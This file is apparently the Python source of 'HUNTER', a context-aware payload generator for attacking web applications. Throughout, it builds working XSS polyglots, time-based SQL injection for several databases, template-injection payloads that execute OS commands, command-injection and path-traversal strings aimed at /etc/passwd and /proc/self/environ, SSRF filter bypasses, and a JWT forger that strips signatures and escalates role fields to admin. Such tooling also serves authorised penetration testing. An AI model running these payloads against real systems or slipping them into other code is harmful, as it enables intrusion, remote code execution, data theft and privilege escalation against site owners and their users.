"""
HUNTER — Polyglot + context-aware payload generator.

Builds payloads tuned to the detected stack instead of spraying generic
payloads at every input.
"""

from __future__ import annotations

from typing import Any


# ── XSS polyglots ─────────────────────────────────────────────────────────────
XSS_POLYGLOT_BREAKOUT = (
    """jaVasCript:/*-/*`/*\\`/*'/*"/**/(/* */oNcliCk=alert() )//"""
    """%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>"""
    """\\x3csVg/<sVg/oNloAd=alert()//>\\x3e"""
)
"""James Kettle's polyglot — works in HTML, JS, attribute, comment, URL contexts."""


def xss_polyglots(callback: str = "alert(document.domain)") -> list[str]:
    return [
        XSS_POLYGLOT_BREAKOUT.replace("alert()", callback),
        f"<svg/onload={callback}>",
        f"<img src=x onerror={callback}>",
        f'"><script>{callback}</script>',
        f'"><svg onload={callback}>',
        f'\';{callback};//',
        f'</script><script>{callback}</script>',
        f'<iframe srcdoc="<script>{callback}</script>">',
        f'<x:x xmlns:x="http://www.w3.org/1999/xhtml"><x:script>{callback}</x:script></x:x>',
        f'<svg><animate onbegin={callback} attributeName=x dur=1s>',
        f'<details open ontoggle={callback}>',
        f'<input autofocus onfocus={callback}>',
    ]


def xss_for_context(ctx: str, callback: str = "alert(1)") -> list[str]:
    """Context-aware XSS payloads."""
    ctx = ctx.lower()
    if ctx in ("attr", "attribute", "tag"):
        return [f'" autofocus onfocus={callback} x="',
                f"' onload={callback} '",
                f'" onmouseover={callback} "']
    if ctx in ("js", "script", "string"):
        return [f"';{callback};//", f'";{callback};//',
                f"\\';{callback};//",
                f"</script><script>{callback}</script>"]
    if ctx in ("url", "href"):
        return [f"javascript:{callback}",
                f"data:text/html,<script>{callback}</script>",
                f"javascript:/*--></title></style></textarea></script><svg onload={callback}>"]
    if ctx in ("css", "style"):
        return [f"x:expression({callback})",
                f"</style><script>{callback}</script>"]
    if ctx == "json":
        return [f'\\";{callback};//', f'\\u003cscript\\u003e{callback}\\u003c/script\\u003e']
    return xss_polyglots(callback)


# ── SQLi by detected DB ───────────────────────────────────────────────────────
def sqli_for_db(db: str, sleep_seconds: int = 5) -> list[str]:
    """Time-based SQLi payloads tailored to the detected database."""
    db = (db or "").lower()
    if "mysql" in db or "maria" in db:
        return [
            f"' AND SLEEP({sleep_seconds})-- ",
            f"' AND (SELECT * FROM (SELECT(SLEEP({sleep_seconds})))a)-- ",
            f"' OR IF(1=1,SLEEP({sleep_seconds}),0)-- ",
            f'\\" AND BENCHMARK(10000000,SHA1(1))-- ',
        ]
    if "postgres" in db or "postgresql" in db:
        return [
            f"' AND pg_sleep({sleep_seconds})-- ",
            f"' OR (SELECT 1 FROM (SELECT pg_sleep({sleep_seconds}))x)-- ",
            f"';SELECT pg_sleep({sleep_seconds});-- ",
        ]
    if "mssql" in db or "sql server" in db:
        return [
            f"';WAITFOR DELAY '0:0:{sleep_seconds}'-- ",
            f"' AND IF(1=1,(WAITFOR DELAY '0:0:{sleep_seconds}'))-- ",
        ]
    if "oracle" in db:
        return [
            f"' AND DBMS_PIPE.RECEIVE_MESSAGE('a',{sleep_seconds})=1-- ",
        ]
    if "sqlite" in db:
        return [
            f"' AND randomblob({sleep_seconds*100000000})-- ",
        ]
    # Unknown — universal time-based set
    return [
        f"' AND SLEEP({sleep_seconds})-- ",
        f"' AND pg_sleep({sleep_seconds})-- ",
        f"';WAITFOR DELAY '0:0:{sleep_seconds}'-- ",
        f"' AND DBMS_PIPE.RECEIVE_MESSAGE('a',{sleep_seconds})=1-- ",
        f"' AND randomblob({sleep_seconds*100000000})-- ",
    ]


# ── SSTI multi-engine probe + RCE ─────────────────────────────────────────────
def ssti_probes() -> dict[str, dict]:
    return {
        "jinja2": {
            "probe": "{{7*7}}",
            "expected": "49",
            "rce": "{{cycler.__init__.__globals__.os.popen('id').read()}}",
            "alt_rce": "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        },
        "twig": {
            "probe": "{{7*7}}",
            "expected": "49",
            "rce": "{{_self.env.registerUndefinedFilterCallback(\"system\")}}{{_self.env.getFilter(\"id\")}}",
        },
        "freemarker": {
            "probe": "${7*7}",
            "expected": "49",
            "rce": '<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}',
        },
        "velocity": {
            "probe": "#set($x=7*7)$x",
            "expected": "49",
            "rce": '#set($x="")#set($rt=$x.class.forName("java.lang.Runtime"))#set($chr=$x.class.forName("java.lang.Character"))#set($str=$x.class.forName("java.lang.String"))#set($ex=$rt.getRuntime().exec("id"))$ex.waitFor()#set($out=$ex.getInputStream())#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end',
        },
        "smarty": {
            "probe": "{$smarty.version}",
            "expected": "smarty",
            "rce": "{php}system('id');{/php}",
        },
        "erb": {
            "probe": "<%= 7*7 %>",
            "expected": "49",
            "rce": "<%= `id` %>",
        },
        "razor": {
            "probe": "@(7*7)",
            "expected": "49",
            "rce": "@System.Diagnostics.Process.Start(\"cmd.exe\",\"/c id\")",
        },
    }


# ── Command injection by OS ───────────────────────────────────────────────────
def cmdi_for_os(os_hint: str = "") -> list[str]:
    h = os_hint.lower()
    nix = [
        "; id",
        "| id",
        "&& id",
        "$(id)",
        "`id`",
        "%0a id",
        "'$(id)'",
        '"|"id"|"',
        "$IFS$9id",     # IFS bypass for filtered spaces
    ]
    win = [
        "& whoami",
        "&& whoami",
        "| whoami",
        "%0Awhoami",
    ]
    if "win" in h or "nt" in h:
        return win
    if "linux" in h or "unix" in h or "darwin" in h:
        return nix
    return nix + win


# ── Path traversal (multi-encoding) ───────────────────────────────────────────
def path_traversal(target_file: str = "etc/passwd", depth: int = 6) -> list[str]:
    payloads = []
    for d in range(2, depth + 1):
        traversal = "../" * d
        payloads.extend([
            traversal + target_file,
            traversal.replace("/", "%2F") + target_file,
            ("..%2f" * d) + target_file,
            ("%2e%2e/" * d) + target_file,
            ("..%252f" * d) + target_file,                        # double encode
            ("%c0%ae%c0%ae/" * d) + target_file,                  # UTF-8 overlong
            ("....//" * d) + target_file,
            ("..\\" * d) + target_file.replace("/", "\\"),        # Windows
        ])
    payloads.extend([
        "/proc/self/environ",
        "/proc/self/cmdline",
        f"php://filter/convert.base64-encode/resource={target_file}",
        "expect://id",
        "file:///etc/passwd",
        f"\\\\?\\C:\\windows\\win.ini",
    ])
    return payloads


# ── SSRF bypass library ──────────────────────────────────────────────────────
def ssrf_bypasses(target_ip: str = "127.0.0.1") -> list[str]:
    """Collection of representations of an IP that bypass naïve filters."""
    if target_ip == "127.0.0.1":
        return [
            "http://127.0.0.1/",
            "http://localhost/",
            "http://[::1]/",
            "http://2130706433/",          # decimal
            "http://0177.0.0.1/",          # octal
            "http://0x7f000001/",          # hex
            "http://127.1/",               # short form
            "http://127.0.0.1.nip.io/",
            "http://127-0-0-1.nip.io/",
            "http://[::ffff:7f00:1]/",
            "http://localtest.me/",
            "http://customer1.app.localhost.my.company.127.0.0.1.nip.io/",
            "http://spoofed.burpcollaborator.net/",
        ]
    return [f"http://{target_ip}/"]


# ── HTML / JSON / XML / form encodings (charset confusion) ──────────────────
def encoding_variants(payload: str) -> list[str]:
    import urllib.parse, html
    return [
        payload,
        urllib.parse.quote(payload),
        urllib.parse.quote(urllib.parse.quote(payload)),  # double
        html.escape(payload),
        payload.encode("utf-7").decode("ascii", errors="ignore"),
        "&#x" + ";&#x".join(f"{ord(c):x}" for c in payload) + ";",  # hex entity
        "&#" + ";&#".join(str(ord(c)) for c in payload) + ";",      # decimal entity
    ]


# ── JWT helper ────────────────────────────────────────────────────────────────
def jwt_attack_set(original_jwt: str) -> list[dict]:
    """Generate an attack set: alg:none, weak HS256, kid traversal, etc."""
    import base64, hmac, hashlib, json
    parts = original_jwt.split(".")
    if len(parts) != 3:
        return []
    def b64d(s): s += "=" * (-len(s) % 4); return base64.urlsafe_b64decode(s)
    def b64e(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

    try:
        h = json.loads(b64d(parts[0]))
        p = json.loads(b64d(parts[1]))
    except Exception:
        return []

    # Escalate role-like fields
    for k in ("role","admin","is_admin","isAdmin","privilege","tier","scope","permissions"):
        if k in p:
            v = p[k]
            if isinstance(v, bool): p[k] = True
            elif isinstance(v, str): p[k] = "admin"
            elif isinstance(v, int): p[k] = 999
            elif isinstance(v, list): p[k] = ["admin"] + list(v)

    new_p = b64e(json.dumps(p, separators=(",",":")).encode())

    attacks = []
    # alg:none
    h_none = dict(h); h_none["alg"] = "none"
    new_h = b64e(json.dumps(h_none, separators=(",",":")).encode())
    attacks.append({"name": "alg=none + escalated payload",
                    "token": f"{new_h}.{new_p}."})

    # kid path traversal
    h_kid = dict(h); h_kid["alg"]="HS256"; h_kid["kid"]="../../../../../dev/null"
    new_h = b64e(json.dumps(h_kid, separators=(",",":")).encode())
    sig = hmac.new(b"", f"{new_h}.{new_p}".encode(), hashlib.sha256).digest()
    attacks.append({"name": "kid path-traversal /dev/null",
                    "token": f"{new_h}.{new_p}.{b64e(sig)}"})

    # kid SQL injection
    h_sql = dict(h); h_sql["alg"]="HS256"; h_sql["kid"]="x'/**/UNION/**/SELECT/**/'secret"
    new_h = b64e(json.dumps(h_sql, separators=(",",":")).encode())
    sig = hmac.new(b"secret", f"{new_h}.{new_p}".encode(), hashlib.sha256).digest()
    attacks.append({"name": "kid SQL injection",
                    "token": f"{new_h}.{new_p}.{b64e(sig)}"})

    # Empty signature
    attacks.append({"name": "empty signature",
                    "token": f"{parts[0]}.{new_p}."})

    return attacks


# ── Universal probe set (use when stack unknown) ─────────────────────────────
UNIVERSAL_PROBES = [
    # Closing characters for common contexts
    "'", '"', "`", "${7*7}", "{{7*7}}", "<%=7*7%>",
    # Newline / control chars
    "\\n", "\\r\\n", "\\0", "%0A", "%0D",
    # Path tricks
    "../../etc/passwd", "..\\..\\windows\\win.ini",
    # Format strings (ancient but sometimes alive)
    "%s%s%s%s%s",
    # Regex catastrophic
    "a" * 10000 + "!",
    # Negative / overflow
    "-1", "0", "999999999999999",
    # Unicode tricks
    "‮", "​",
    # HTTP control
    "%0d%0aSet-Cookie:hunter=1",
    # SQL universal
    "' OR '1'='1", "1' AND 1=1-- ",
]
